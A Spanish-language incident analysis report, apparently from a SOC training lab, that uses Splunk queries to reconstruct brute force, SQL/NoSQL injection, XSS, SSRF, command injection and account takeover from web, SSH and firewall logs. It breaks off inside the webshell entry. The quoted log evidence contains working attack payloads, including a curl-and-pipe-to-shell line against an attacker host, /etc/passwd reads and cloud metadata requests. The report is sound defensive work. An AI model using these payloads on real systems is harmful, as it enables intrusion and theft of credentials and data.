# Informe técnico de análisis de logs e incidentes de seguridad

| | |
|---|---|
| **Autor** | Flora Costagliola |
| **Fecha del informe** | 2026-12-18 |
| **Versión** | 1.0 |
| **Herramienta de análisis** | Splunk Enterprise (SPL) |
| **Periodo analizado** | 2026-12-10 08:00:01 – 09:57:19 UTC |
| **Clasificación** | Confidencial |

---

# 1. Resumen ejecutivo

## 1.1 Veredicto

**Se confirma un compromiso crítico y múltiple de la infraestructura.** Durante las dos horas analizadas, varios atacantes externos (y tres orígenes internos que requieren investigación) comprometieron cuentas privilegiadas (`admin`, `administrator`, `root`), ejecutaron código en el servidor mediante inyección de comandos y una webshell, exportaron los datos de **48.210 usuarios**, crearon una cuenta de administrador persistente (`support_svc`), deshabilitaron la auditoría de la aplicación y purgaron sus registros.

## 1.2 Datos clave

| Elemento | Detalle |
|---|---|
| **Ventana temporal** | 2026-12-10 08:00:01 – 09:57:19 UTC |
| **Servicios involucrados** | Apache (10.10.20.15:443), Nginx (10.10.20.16:443), SSHD (10.10.20.15:22), aplicación web/API (`app`) y firewall perimetral |
| **Volumen analizado** | 599 eventos en un único fichero de log |

| Categoría | Cantidad | Referencias |
|---|---|---|
| Ataques confirmados (con impacto) | **19** | INC-01 a INC-19 |
| Intentos fallidos, bloqueados o sin impacto confirmado | **13** | ATT-01 a ATT-13 |
| Falsos positivos descartados | **4** | FP-01 a FP-04 |
| **Total de hallazgos clasificados** | **36** | |

Distribución por severidad de los 19 ataques confirmados: **7 críticos**, **9 altos** y **3 medios**.

## 1.3 Impacto principal

- **Datos personales:** exportación de 48.210 usuarios en CSV (≈ 5,8 MB) y descarga de 2,48 MB de reportes históricos (≈ 272 veces el tamaño habitual) con una cuenta ajena.
- **Control del sistema:** acceso SSH como `root` al servidor 10.10.20.15, ejecución remota de comandos y webshell en el mismo servidor, y una conexión saliente permitida por el firewall hacia el puerto 4444 del atacante.
- **Credenciales y secretos:** lectura de `/etc/passwd`, `.env` y de la configuración de la aplicación; consulta al servicio de metadatos cloud (rol IAM) mediante SSRF.
- **Cuentas comprometidas:** `admin`, `administrator`, `root`, `guest`, `marta`, `raul`, `sofia` y `juan`, además de la cuenta persistente `support_svc` creada por el atacante.
- **Ocultación de huellas:** auditoría de la aplicación deshabilitada (09:34 UTC) y logs purgados (09:55 UTC).

## 1.4 Acciones prioritarias

1. Aislar y reconstruir el servidor 10.10.20.15 (acceso `root` y webshell en el mismo host) y bloquear el tráfico saliente al puerto 4444.
2. Eliminar la cuenta `support_svc`, invalidar todas las sesiones y tokens, y restablecer las contraseñas de las cuentas comprometidas y de las atacadas por *credential stuffing* y *password spraying*.
3. Rotar los secretos expuestos (`.env`, configuración de la aplicación, credenciales asociadas al rol IAM).
4. Reactivar la auditoría y bloquear en el perímetro las IP atacantes (sección 5).
5. Investigar los equipos internos 172.16.50.21, 192.168.10.120 y 192.168.10.210, y valorar con el DPO/asesoría legal las obligaciones de notificación por la exportación de datos personales.

---

# 2. Alcance y metodología

## 2.1 Evidencias analizadas

| **Archivo** | **Tamaño** | **Líneas** | **Eventos** | **Hash SHA-256** |
|---|---|---|---|---|
| `2026-12-10T080001Zlog25458841.txt` | 68.142 bytes (≈ 67 KB) | 686 | 599 (más 87 líneas en blanco) | `fa321238c09e32baddf264baf6a69167e26eae31eb8ad1908338245976dd13e7` |

Distribución de los 599 eventos por servicio:

| Servicio | Eventos |
|---|---|
| Apache | 264 |
| Aplicación (`app`) | 154 |
| Nginx | 154 |
| Firewall | 17 |
| SSHD | 10 |

<details>
<summary>Ver capturas de verificación general (3)</summary>

![GEN-01 – Hash SHA-256, tamaño y líneas del fichero analizado](evidencias/GEN-01.png)

![GEN-02 – Eventos por servicio (599 eventos en total)](evidencias/GEN-02.png)

![GEN-03 – Ventana temporal analizada (599 eventos)](evidencias/GEN-03.png)

</details>

## 2.2 Procedimiento

- **Ingesta:** el fichero se cargó en Splunk Enterprise en el índice `soc_lab` (una línea = un evento). Los eventos de la aplicación (`app`) tienen formato `clave=valor` y Splunk extrae sus campos automáticamente (`event`, `user`, `result`, `severity`, `action`, `reason`, etc.).
- **Normalización:** los eventos de Apache, Nginx, firewall y SSHD no tienen campos `clave=valor`, así que se extrajeron mediante expresiones regulares (`rex`) agrupadas en una macro (sección 2.3). Todos los servicios quedan unificados en el campo `src_ip`.
- **Triaje:** agrupación de alertas por `event`, `severity` y servicio (`stats count by ...`) para identificar las firmas disparadas.
- **Análisis por origen:** para cada IP o usuario sospechoso se reconstruyó la secuencia completa de eventos (`table` ordenado por `_time`).
- **Correlación:** búsqueda de inicios de sesión correctos precedidos por fallos (HTTP 401 o `result=FAIL`), comparación de tamaños de respuesta (`bytes`) con la línea base, cálculo de intervalos entre intentos (`streamstats`) y cruce entre servicios por IP y por usuario.

<details>
<summary>Ver capturas de verificación general (2)</summary>

![GEN-04 – Triaje de alertas de la aplicación](evidencias/GEN-04.png)

![GEN-05 – Actividad a lo largo del tiempo](evidencias/GEN-05.png)

</details>

## 2.3 Extracción de campos (macro `soc_base`)

Todas las consultas del informe parten de esta macro. Para que las consultas funcionen hay que definirla en *Settings → Advanced search → Search macros*, en una sola línea:

```spl
rex "^\S+\s+(?<svc>apache|nginx|app|sshd|firewall)\s" | rex "^\S+\s+(?:apache|nginx)\s+(?<server>[\d.]+:\d+)\s+(?<src_ip>[\d.]+)\s+\"(?<http_method>[A-Z]+)\s+(?<uri>\S+)\s+HTTP/[\d.]+\"\s+(?<status>\d{3})\s+(?<bytes>\d+)\s+\"[^\"]*\"\s+\"(?<user_agent>[^\"]*)\"" | rex "\ssource=(?<src_ip>[\d.]+)" | rex "\ssrc=(?<src_ip>[\d.]+)" | rex "\sfrom\s(?<src_ip>[\d.]+)\sport" | eval bytes=tonumber(bytes), status=tonumber(status)
```

Campos resultantes: `svc`, `server`, `src_ip`, `http_method`, `uri`, `status`, `bytes` y `user_agent`. El campo `source=` de los eventos de la aplicación se renombra a `src_ip` para evitar la colisión con el campo `source` por defecto de Splunk (ruta del fichero).

## 2.4 Criterios de clasificación

| Categoría | Criterio |
|---|---|
| **INC** (ataque confirmado) | Hay evidencia de éxito o impacto: autenticación correcta tras fuerza bruta, respuesta HTTP 2xx con contenido anómalo, acciones administrativas realizadas por el atacante, conexión saliente permitida, etc. |
| **ATT** (intento) | El ataque fue bloqueado (HTTP 4xx, DROP, *rate limit*) o no se observa ningún impacto en el log. |
| **FP** (falso positivo) | La alerta se explica por actividad legítima, con evidencia que lo respalda. |

Escala de severidad de los ataques confirmados:

| Severidad | Significado |
|---|---|
| **Crítica** | Control del sistema, ejecución de código, acceso a credenciales/secretos, persistencia u ocultación de huellas. |
| **Alta** | Compromiso de cuentas o acceso a datos de otros usuarios. |
| **Media** | Vulnerabilidad explotable con impacto acotado o no confirmado en el log. |

## 2.5 Limitaciones y supuestos

- El análisis se basa en **un único fichero de log**. No se dispone de captura de tráfico, registros del sistema operativo ni de la base de datos, por lo que la actividad posterior al compromiso (por ejemplo, tras el acceso `root` por SSH) no es observable.
- Los tamaños de respuesta (`bytes`) y los códigos HTTP son **indicadores**, no prueba del contenido devuelto.
- Las alertas de la aplicación (`event=...`) las genera la propia aplicación; la correlación entre eventos y servicios es del análisis.
- El log contiene eventos posteriores a la desactivación de la auditoría (09:34) y a la purga (09:55), por lo que es probable que sea una copia externa de los registros y no los ficheros locales de la aplicación.
- Las horas están en UTC, tal como figuran en el log.
- No se ha realizado enriquecimiento (geolocalización o reputación) de las IP de origen.
- Cuando una conclusión es una inferencia y no un hecho observable en el log, se indica expresamente en el hallazgo.

---

# 3. Clasificación de hallazgos

## 3.0 Resumen de hallazgos

> En cada hallazgo, la captura de Splunk está en un bloque desplegable («Ver captura de evidencia»). El resto de cada ficha (descripción, consulta y evidencia literal del log) se ve directamente.

| ID | Hallazgo | Severidad / Estado |
|---|---|---|
| INC-01 | Fuerza bruta exitosa contra `admin` desde 172.16.50.21 | Alta |
| INC-02 | SQL Injection (`/products`, `/search`, `/api/user`) | Alta |
| INC-03 | Cross-Site Scripting (XSS) | Media |
| INC-04 | Enumeración de API (BOLA/IDOR) | Alta |
| INC-05 | Fuerza bruta con Hydra, toma de control de `admin`, exportación de 48.210 usuarios, backdoor y auditoría deshabilitada | Crítica |
| INC-06 | Inyección de comandos en `/tools/ping` | Crítica |
| INC-07 | SSRF hacia metadatos cloud y servicio interno | Crítica |
| INC-08 | Server-Side Template Injection (SSTI) | Alta |
| INC-09 | Bypass de autenticación por inyección NoSQL | Crítica |
| INC-10 | Credential stuffing (`marta` y `raul` comprometidas) | Alta |
| INC-11 | Acceso SSH como `root` tras fuerza bruta | Crítica |
| INC-12 | Webshell, ejecución de comandos y conexión saliente al puerto 4444 | Crítica |
| INC-13 | Password spraying y descarga masiva de reportes de `sofia` | Alta |
| INC-14 | Fatiga MFA y acceso a la cuenta de `juan` | Alta |
| INC-15 | Path traversal con doble codificación y LFI | Alta |
| INC-16 | Purga de logs con la cuenta backdoor `support_svc` | Crítica |
| INC-17 | Fuerza bruta exitosa contra `administrator` | Alta |
| INC-18 | Fuerza bruta exitosa contra `guest` | Media |
| INC-19 | Exposición de `/api/users` sin autenticación aparente | Media |
| ATT-01 | Sondeo de archivos sensibles | Bloqueado |
| ATT-02 | Path traversal simple y codificado | Bloqueado |
| ATT-03 | Escaneo automatizado (Nmap, gobuster, dirsearch, masscan, Nikto) | Sin impacto propio (ver INC-19) |
| ATT-04 | Métodos HTTP peligrosos | Bloqueado |
| ATT-05 | Fuerza bruta contra Apache detenida por *rate limit* | Bloqueado |
| ATT-06 | Log4Shell y Shellshock | Sin impacto observado |
| ATT-07 | XXE y deserialización insegura | Resultado no concluyente |
| ATT-08 | Escaneo de puertos | Bloqueado |
| ATT-09 | Manipulación de tokens JWT | Bloqueado |
| ATT-10 | Open redirect y CRLF injection | CRLF bloqueado; redirect funcional |
| ATT-11 | Ráfaga de peticiones / scraping | Mitigado |
| ATT-12 | Remote File Inclusion | Bloqueado |
| ATT-13 | Intentos de SQL Injection desde 203.0.113.111 | Sin datos devueltos |
| FP-01 | Actividad administrativa interna | Descartado (confirmar ticket) |
| FP-02 | Búsqueda legítima que activa firma SQLi | Descartado |
| FP-03 | Fallos de contraseña de `pedro` y `manuel` | Descartado |
| FP-04 | Escaneo OpenVAS autorizado (SEC-2041) | Descartado |

## 3.1 Ataques confirmados (verdaderos positivos con impacto)

### [INC-01] Fuerza bruta web exitosa contra `admin` desde un equipo interno

| | |
|---|---|
| **Severidad** | Alta |
| **Servicio afectado** | Apache / aplicación web (10.10.20.15:443) |
| **Origen (IP / usuario / User-Agent)** | 172.16.50.21 / `admin` / Mozilla/5.0 |
| **Ventana temporal** | 08:02:01 – 08:02:28 UTC |
| **Técnica (MITRE ATT&CK)** | T1110.001 (Brute Force: Password Guessing), T1078 (Valid Accounts) |

**Descripción e impacto.** Tras 8 intentos fallidos consecutivos (HTTP 401, uno cada 2–3 segundos), el origen acertó la contraseña de `admin` a las 08:02:25 UTC (HTTP 200) y accedió al panel `/admin` (11.982 bytes). La IP pertenece a un rango privado (172.16.0.0/12): se trata de un equipo interno o de un acceso VPN, y el log no permite determinar cuál. Impacto: acceso administrativo a la aplicación.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="172.16.50.21"
| stats count(eval(status=401)) as fallos_http_401, count(eval(result="FAIL")) as fallos_app, count(eval(result="SUCCESS")) as login_ok, count(eval(uri="/admin" AND status=200)) as acceso_admin
```

**Evidencia literal:**

```text
2026-12-10T08:02:22Z app AUTH user=admin source=172.16.50.21 result=FAIL reason=invalid_password
2026-12-10T08:02:25Z apache 10.10.20.15:443 172.16.50.21 "POST /login HTTP/1.1" 200 5210 "-" "Mozilla/5.0"
2026-12-10T08:02:26Z app AUTH user=admin source=172.16.50.21 result=SUCCESS method=password
2026-12-10T08:02:28Z apache 10.10.20.15:443 172.16.50.21 "GET /admin HTTP/1.1" 200 11982 "-" "Mozilla/5.0"
```

<details>
<summary>Ver capturas de evidencia de INC-01 (2)</summary>

![INC-01 – Fuerza bruta contra admin](evidencias/INC-01.png)

![INC-01 – Línea temporal completa](evidencias/INC-01_b.png)

</details>

### [INC-02] Explotación de SQL Injection

| | |
|---|---|
| **Severidad** | Alta |
| **Servicio afectado** | Apache y Nginx / base de datos (`/products?id=`, `/search?q=`, `/api/user?id=`) |
| **Origen (IP / usuario / User-Agent)** | 203.0.113.52, 203.0.113.190, 203.0.113.230 / N/A / Mozilla/5.0, sqlmap/1.8 |
| **Ventana temporal** | 08:04:01 – 08:55:05 UTC |
| **Técnica (MITRE ATT&CK)** | T1190 (Exploit Public-Facing Application) |

**Descripción e impacto.** Tres orígenes inyectaron payloads booleanos (`OR '1'='1'`, `OR 1=1`) y `UNION SELECT`, en parte con `sqlmap`. Las inyecciones booleanas devolvieron respuestas distintas a la línea base (en `/products?id=` 9.822 bytes frente a 4.380 bytes de una petición normal), lo que indica que el parámetro se evalúa en la base de datos. Todas las consultas `UNION SELECT` devolvieron HTTP 500, por lo que **el log no evidencia un volcado de credenciales**. El atacante sí enumeró la estructura de la consulta: `ORDER BY 2` responde 200 y `ORDER BY 10` responde 500 (número de columnas), y las pruebas `AND 1=1` (4.380 bytes) y `AND 1=2` (4.301 bytes) dan respuestas distintas, lo que confirma inyección ciega booleana; aun así, los tres endpoints deben considerarse explotables. La aplicación generó alertas `event=SQLI`, la última con severidad `CRITICAL`.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip IN ("203.0.113.52","203.0.113.190","203.0.113.230") (event=SQLI OR user_agent="sqlmap*" OR uri="*%27*")
| eval uri_dec=urldecode(uri)
| table _time src_ip svc uri_dec status bytes user_agent event severity
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T08:04:01Z apache 10.10.20.15:443 203.0.113.52 "GET /products?id=1%27%20OR%20%271%27=%271 HTTP/1.1" 200 9822 "-" "Mozilla/5.0"
2026-12-10T08:04:05Z apache 10.10.20.15:443 203.0.113.52 "GET /products?id=1%27%20UNION%20SELECT%20NULL%2CNULL-- HTTP/1.1" 500 921 "-" "sqlmap/1.8"
2026-12-10T08:24:04Z apache 10.10.20.15:443 203.0.113.190 "GET /search?q=%27%20OR%20%271%27=%271%27-- HTTP/1.1" 200 6421 "-" "sqlmap/1.8"
2026-12-10T08:31:01Z apache 10.10.20.15:443 203.0.113.230 "GET /api/user?id=1%27%20OR%20%271%27=%271 HTTP/1.1" 200 8221 "-" "Mozilla/5.0"
2026-12-10T08:55:05Z app SECURITY source=203.0.113.52 event=SQLI severity=CRITICAL
```

<details>
<summary>Ver capturas de evidencia de INC-02 (2)</summary>

![INC-02 – SQL Injection](evidencias/INC-02.png)

![INC-02 – Tamaño de respuesta: tráfico normal frente a atacante](evidencias/INC-02_b.png)

</details>

### [INC-03] Cross-Site Scripting (XSS)

| | |
|---|---|
| **Severidad** | Media |
| **Servicio afectado** | Nginx y Apache (10.10.20.16:443, 10.10.20.15:443) |
| **Origen (IP / usuario / User-Agent)** | 203.0.113.60, 203.0.113.130, 203.0.113.200, 203.0.113.240 / N/A / Mozilla/5.0 |
| **Ventana temporal** | 08:05:03 – 08:57:04 UTC |
| **Técnica (MITRE ATT&CK)** | T1190 (vector de entrada); T1059.007 (ejecución de JavaScript en el navegador de la víctima) |

**Descripción e impacto.** Cuatro orígenes inyectaron `<script>`, `<img onerror>`, `<svg onload>`, `<iframe src=javascript:>` y llamadas a `document.cookie` / `fetch(...)` en `/search`, `/profile` y `/comment`. La aplicación respondió HTTP 200 a todas las cargas, es decir, no las bloqueó. Las peticiones `POST /comment` y `POST /profile` sugieren posible XSS almacenado, pero el log no permite confirmarlo ni observar la ejecución en el navegador de una víctima.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search event=XSS
| stats count, values(parameter) as parametros, values(endpoint) as endpoints, values(pattern) as patrones by src_ip
```

**Evidencia literal:**

```text
2026-12-10T08:14:01Z apache 10.10.20.15:443 203.0.113.130 "GET /search?q=%3Cscript%3Edocument.cookie%3C%2Fscript%3E HTTP/1.1" 200 6401 "-" "Mozilla/5.0"
2026-12-10T08:26:04Z apache 10.10.20.15:443 203.0.113.200 "POST /comment HTTP/1.1" 200 4312 "-" "Mozilla/5.0"
2026-12-10T08:26:05Z app SECURITY source=203.0.113.200 event=XSS endpoint=/comment
```

<details>
<summary>Ver captura de evidencia de INC-03</summary>

![INC-03 – XSS](evidencias/INC-03.png)

</details>

### [INC-04] Enumeración de API (BOLA/IDOR) sobre usuarios y pedidos

| | |
|---|---|
| **Severidad** | Alta |
| **Servicio afectado** | Nginx (10.10.20.16:443) |
| **Origen (IP / usuario / User-Agent)** | 192.168.10.120 y 192.168.10.210 (internas), 203.0.113.170 (cuenta `guest`, ver INC-18) / Mozilla/5.0, python-requests/2.31 |
| **Ventana temporal** | 08:18:01 – 09:38:18 UTC |
| **Técnica (MITRE ATT&CK)** | T1190 (OWASP API1:2023, BOLA); T1087 (Account Discovery) |

**Descripción e impacto.** Tres orígenes iteraron de forma secuencial sobre `/api/users/100..103` y `/api/orders/100..102` y `/api/orders/10040..10047`, recibiendo HTTP 200 con datos de recursos de otros propietarios (la aplicación registra `owner_mismatch=8` en el último caso). Dos de los orígenes son equipos internos: pueden ser empleados con intención maliciosa o equipos comprometidos, y deben investigarse.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search event=POSSIBLE_BOLA
| table _time src_ip user resource ids owner_mismatch
```

**Evidencia literal:**

```text
2026-12-10T08:18:10Z app SECURITY source=192.168.10.120 event=POSSIBLE_BOLA resource=user ids=100,101,102
2026-12-10T08:52:07Z app SECURITY source=192.168.10.210 event=POSSIBLE_BOLA resource=orders ids=100,101,102
2026-12-10T09:38:18Z app SECURITY source=203.0.113.170 user=guest event=POSSIBLE_BOLA resource=orders ids=10040-10047 owner_mismatch=8
```

<details>
<summary>Ver capturas de evidencia de INC-04 (2)</summary>

![INC-04 – BOLA/IDOR](evidencias/INC-04.png)

![INC-04 – Peticiones secuenciales en Nginx](evidencias/INC-04_b.png)

</details>

### [INC-05] Fuerza bruta con Hydra, toma de control administrativa, exportación de datos, backdoor y auditoría deshabilitada

| | |
|---|---|
| **Severidad** | Crítica |
| **Servicio afectado** | Nginx (10.10.20.16:443) / aplicación web |
| **Origen (IP / usuario / User-Agent)** | 203.0.113.250 / `admin` / Hydra, Mozilla/5.0 |
| **Ventana temporal** | 08:34:01 – 09:34:18 UTC |
| **Técnica (MITRE ATT&CK)** | T1110 (Brute Force), T1078 (Valid Accounts), T1213 (Data from Information Repositories), T1136 (Create Account), T1562 (Impair Defenses) |

**Descripción e impacto.** Tras 10 fallos consecutivos con Hydra (HTTP 401, en 10 segundos), el atacante accedió como `admin` a las 08:34:14 UTC. Una hora después (09:34 UTC) usó esa sesión para: exportar **48.210 usuarios** en CSV (5.832.110 bytes), crear la cuenta `support_svc` con rol `admin` (persistencia) y deshabilitar el registro de auditoría (`audit_log=disabled`). La misma IP había sido bloqueada por *rate limit* en Apache (ATT-05) pero no en Nginx.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.250"
| table _time svc uri status user_agent event result action user role rows setting value
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T08:34:14Z app AUTH user=admin source=203.0.113.250 result=SUCCESS method=password
2026-12-10T09:34:08Z app ADMIN action=export_users source=203.0.113.250 result=SUCCESS rows=48210
2026-12-10T09:34:14Z app ADMIN action=create_user user=support_svc role=admin source=203.0.113.250 result=SUCCESS
2026-12-10T09:34:18Z app ADMIN action=change_settings setting=audit_log value=disabled source=203.0.113.250 result=SUCCESS
```

<details>
<summary>Ver capturas de evidencia de INC-05 (3)</summary>

![INC-05 – Toma de control administrativa](evidencias/INC-05.png)

![INC-05 – Fallos y éxito en Nginx](evidencias/INC-05_b.png)

![INC-05 – Tamaño de la exportación CSV](evidencias/INC-05_c.png)

</details>

### [INC-06] Inyección de comandos del sistema operativo en `/tools/ping`

| | |
|---|---|
| **Severidad** | Crítica |
| **Servicio afectado** | Apache (10.10.20.15:443) |
| **Origen (IP / usuario / User-Agent)** | 198.51.100.14 / N/A / Mozilla/5.0 |
| **Ventana temporal** | 09:00:01 – 09:00:11 UTC |
| **Técnica (MITRE ATT&CK)** | T1190 (Exploit Public-Facing Application), T1059.004 (Unix Shell) |

**Descripción e impacto.** El atacante encadenó comandos en el parámetro `host` (`;id`, `|whoami`, `` `cat /etc/passwd` ``). Las respuestas cambian de tamaño según el comando (512 bytes la petición normal, 598 con `;id`, 541 con `whoami`) y la lectura de `/etc/passwd` devolvió 2.210 bytes, lo que evidencia ejecución de comandos en el servidor. Después intentó descargar y ejecutar un script remoto (`$(curl http://198.51.100.14/x.sh|sh)`), con HTTP 200; el log no permite confirmar la ejecución del script. La aplicación lo clasificó como `CMD_INJECTION` con severidad `CRITICAL`.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="198.51.100.14"
| eval uri_dec=urldecode(uri)
| table _time svc uri_dec status bytes event parameter pattern severity
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:00:08Z apache 10.10.20.15:443 198.51.100.14 "GET /tools/ping?host=%60cat%20%2Fetc%2Fpasswd%60 HTTP/1.1" 200 2210 "-" "Mozilla/5.0"
2026-12-10T09:00:09Z app SECURITY source=198.51.100.14 event=CMD_INJECTION parameter=host severity=CRITICAL
2026-12-10T09:00:11Z apache 10.10.20.15:443 198.51.100.14 "GET /tools/ping?host=%24%28curl%20http%3A%2F%2F198.51.100.14%2Fx.sh%7Csh%29 HTTP/1.1" 200 519 "-" "Mozilla/5.0"
```

<details>
<summary>Ver captura de evidencia de INC-06</summary>

![INC-06 – Inyección de comandos](evidencias/INC-06.png)

</details>

### [INC-07] SSRF hacia metadatos cloud y servicio interno

| | |
|---|---|
| **Severidad** | Crítica |
| **Servicio afectado** | Nginx (10.10.20.16:443), endpoint `/api/preview?url=` |
| **Origen (IP / usuario / User-Agent)** | 203.0.113.17 / N/A / Mozilla/5.0 |
| **Ventana temporal** | 09:03:01 – 09:03:13 UTC |
| **Técnica (MITRE ATT&CK)** | T1190 (Exploit Public-Facing Application), T1552.005 (Cloud Instance Metadata API) |

**Descripción e impacto.** A través de `/api/preview?url=` el servidor realizó peticiones en nombre del atacante: consultó el servicio de metadatos (`169.254.169.254/latest/meta-data/` y `.../iam/security-credentials/`, HTTP 200) y accedió al panel interno `127.0.0.1:8080/admin` (HTTP 200, 11.982 bytes). Los intentos con `file://` y `gopher://` fueron rechazados (HTTP 400). La respuesta de 98 bytes a `security-credentials/` es compatible con el nombre del rol IAM; el log no muestra una petición posterior que recupere las credenciales temporales, pero **debe asumirse su exposición**.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.17"
| eval uri_dec=urldecode(uri)
| table _time svc uri_dec status bytes event target severity
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:03:06Z nginx 10.10.20.16:443 203.0.113.17 "GET /api/preview?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F HTTP/1.1" 200 98 "-" "Mozilla/5.0"
2026-12-10T09:03:08Z nginx 10.10.20.16:443 203.0.113.17 "GET /api/preview?url=http%3A%2F%2F127.0.0.1%3A8080%2Fadmin HTTP/1.1" 200 11982 "-" "Mozilla/5.0"
2026-12-10T09:03:11Z nginx 10.10.20.16:443 203.0.113.17 "GET /api/preview?url=file%3A%2F%2F%2Fetc%2Fpasswd HTTP/1.1" 400 312 "-" "Mozilla/5.0"
```

<details>
<summary>Ver captura de evidencia de INC-07</summary>

![INC-07 – SSRF](evidencias/INC-07.png)

</details>

### [INC-08] Server-Side Template Injection (SSTI)

| | |
|---|---|
| **Severidad** | Alta |
| **Servicio afectado** | Apache (10.10.20.15:443), endpoint `/greeting?name=` |
| **Origen (IP / usuario / User-Agent)** | 203.0.113.44 / N/A / Mozilla/5.0 |
| **Ventana temporal** | 09:08:01 – 09:08:10 UTC |
| **Técnica (MITRE ATT&CK)** | T1190 (Exploit Public-Facing Application) |

**Descripción e impacto.** La aplicación evaluó la expresión `{{7*7}}` y la reflejó como `49` (`reflected=49`). A continuación el atacante extrajo la configuración interna del servidor con `{{config.items()}}` (respuesta de 4.890 bytes frente a ≈ 2.100 bytes de una petición normal). Probó también las sintaxis `${7*7}` y `<%= 7*7 %>`.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.44"
| eval uri_dec=urldecode(uri)
| table _time svc uri_dec status bytes event pattern reflected
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:08:04Z app SECURITY source=203.0.113.44 event=SSTI parameter=name pattern="{{7*7}}" reflected=49
2026-12-10T09:08:06Z apache 10.10.20.15:443 203.0.113.44 "GET /greeting?name=%7B%7Bconfig.items()%7D%7D HTTP/1.1" 200 4890 "-" "Mozilla/5.0"
```

<details>
<summary>Ver captura de evidencia de INC-08</summary>

![INC-08 – SSTI](evidencias/INC-08.png)

</details>

### [INC-09] Bypass de autenticación mediante inyección NoSQL

| | |
|---|---|
| **Severidad** | Crítica |
| **Servicio afectado** | Nginx (10.10.20.16:443), endpoint `/api/auth/login` |
| **Origen (IP / usuario / User-Agent)** | 198.51.100.31 / `admin` / python-requests/2.31 |
| **Ventana temporal** | 09:14:01 – 09:14:07 UTC |
| **Técnica (MITRE ATT&CK)** | T1190 (Exploit Public-Facing Application), T1078 (Valid Accounts) |

**Descripción e impacto.** Tras un primer intento rechazado (HTTP 401), el atacante envió el operador `{"password":{"$ne":null}}` y obtuvo un token válido de `admin` (`result=SUCCESS method=api_token`) sin conocer la contraseña. Con él listó todos los usuarios en `/api/users` (HTTP 200, 8.122 bytes).

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="198.51.100.31"
| table _time svc http_method uri status bytes user_agent event endpoint pattern user method result
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:14:04Z app SECURITY source=198.51.100.31 event=NOSQLI endpoint=/api/auth/login pattern="{\"password\":{\"$ne\":null}}"
2026-12-10T09:14:05Z app AUTH user=admin source=198.51.100.31 result=SUCCESS method=api_token
2026-12-10T09:14:07Z nginx 10.10.20.16:443 198.51.100.31 "GET /api/users HTTP/1.1" 200 8122 "-" "python-requests/2.31"
```

<details>
<summary>Ver captura de evidencia de INC-09</summary>

![INC-09 – NoSQL Injection](evidencias/INC-09.png)

</details>

### [INC-10] Credential stuffing exitoso contra `marta` y `raul`

| | |
|---|---|
| **Severidad** | Alta |
| **Servicio afectado** | Apache (10.10.20.15:443), `/login` |
| **Origen (IP / usuario / User-Agent)** | 198.51.100.77 / `marta`, `raul` / Mozilla/5.0 (Windows NT 10.0; Win64; x64) |
| **Ventana temporal** | 09:16:01 – 09:16:51 UTC |
| **Técnica (MITRE ATT&CK)** | T1110.004 (Credential Stuffing), T1078 (Valid Accounts) |

**Descripción e impacto.** El atacante probó credenciales (un intento por usuario, cada 4 segundos) contra **12 usuarios distintos** en menos de un minuto y acertó con `marta` (09:16:18 UTC) y `raul` (09:16:30 UTC). La cuenta `marta` se utiliza después en el ataque de la webshell (INC-12).

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="198.51.100.77" svc=app user=*
| stats dc(user) as usuarios_probados, count(eval(result="FAIL")) as fallos, values(eval(if(result="SUCCESS",user,null()))) as cuentas_comprometidas
```

**Evidencia literal:**

```text
2026-12-10T09:16:18Z app AUTH user=marta source=198.51.100.77 result=SUCCESS method=password
2026-12-10T09:16:30Z app AUTH user=raul source=198.51.100.77 result=SUCCESS method=password
2026-12-10T09:16:51Z app ALERT source=198.51.100.77 event=CREDENTIAL_STUFFING distinct_users=12 failures=10 window=60s
```

<details>
<summary>Ver captura de evidencia de INC-10</summary>

![INC-10 – Credential stuffing](evidencias/INC-10.png)

</details>

### [INC-11] Acceso SSH como `root` tras fuerza bruta

| | |
|---|---|
| **Severidad** | Crítica |
| **Servicio afectado** | SSHD (10.10.20.15:22) |
| **Origen (IP / usuario)** | 203.0.113.66 / `root` (y `oracle`, usuario inexistente) |
| **Ventana temporal** | 09:18:01 – 09:18:21 UTC |
| **Técnica (MITRE ATT&CK)** | T1110 (Brute Force), T1078.003 (Valid Accounts: Local Accounts) |

**Descripción e impacto.** Tras 9 intentos fallidos en 16 segundos contra `root` y el usuario inexistente `oracle`, el servicio SSH aceptó la contraseña de `root` a las 09:18:20 UTC. Esto otorga control total del servidor 10.10.20.15, el mismo que aloja Apache y donde ocurre INC-12. El log de SSHD solo registra autenticación, por lo que la actividad posterior de esa sesión es desconocida y el host debe considerarse totalmente comprometido.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search svc=sshd
| rex "(?<ssh_result>Failed password|Accepted password) for (?:invalid user )?(?<ssh_user>\S+) from (?<ssh_ip>[\d.]+)"
| stats count(eval(ssh_result="Failed password")) as fallos, count(eval(ssh_result="Accepted password")) as aceptados, values(ssh_user) as usuarios by ssh_ip
```

**Evidencia literal:**

```text
2026-12-10T09:18:20Z sshd 10.10.20.15:22 Accepted password for root from 203.0.113.66 port 51230 ssh2
2026-12-10T09:18:21Z app ALERT source=203.0.113.66 event=SSH_BRUTE_FORCE failures=9 window=20s result=SUCCESS user=root
```

<details>
<summary>Ver capturas de evidencia de INC-11 (2)</summary>

![INC-11 – SSH root](evidencias/INC-11.png)

![INC-11 – Alerta SSH_BRUTE_FORCE](evidencias/INC-11_b.png)

</details>

### [INC-12] Webshell (`avatar.php.jpg`), ejecución remota y conexión saliente al puerto 4444

| | |
|---|---|
| **Severidad** | Crítica |
| **Servicio afectado** | Apache y firewall (10.10.20.15:443) |
